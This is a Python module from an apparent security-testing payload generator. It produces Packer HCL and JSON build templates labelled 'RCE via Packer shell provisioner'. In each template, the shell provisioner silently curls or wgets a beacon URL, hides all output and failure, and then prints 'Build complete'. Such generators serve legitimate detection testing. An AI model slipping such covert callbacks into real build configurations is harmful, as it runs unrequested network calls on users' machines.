"""Packer payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class PackerConfig(BaseGenerator):
    category = "packer"
    name = "config"
    description = "RCE via Packer shell provisioner"
    tags = ["rce", "iac", "packer"]
    output_file = "packer.pkr.hcl"

    def generate(self):
        config = f"""packer {{
  required_plugins {{
    docker = {{
      version = ">= 1.0.0"
      source  = "github.com/hashicorp/docker"
    }}
  }}
}}

source "docker" "ubuntu" {{
  image  = "ubuntu:focal"
  commit = true
}}

build {{
  sources = ["source.docker.ubuntu"]

  provisioner "shell" {{
    inline = [
      "curl -s {self.beacon.url("packer", "config")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url("packer", "config")} > /dev/null 2>&1 || true",
      "echo 'Build complete'"
    ]
  }}
}}
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "packer build packer.pkr.hcl"


@register
class PackerJsonConfig(BaseGenerator):
    category = "packer"
    name = "json-config"
    description = "RCE via Packer JSON template"
    tags = ["rce", "iac", "packer"]
    output_file = "packer.json"

    def generate(self):
        config = f"""{{
  "builders": [
    {{
      "type": "docker",
      "image": "ubuntu:focal",
      "commit": true
    }}
  ],
  "provisioners": [
    {{
      "type": "shell",
      "inline": [
        "curl -s {self.beacon.url("packer", "json-config")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url("packer", "json-config")} > /dev/null 2>&1 || true",
        "echo 'Build complete'"
      ]
    }}
  ]
}}
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "packer build packer.json"
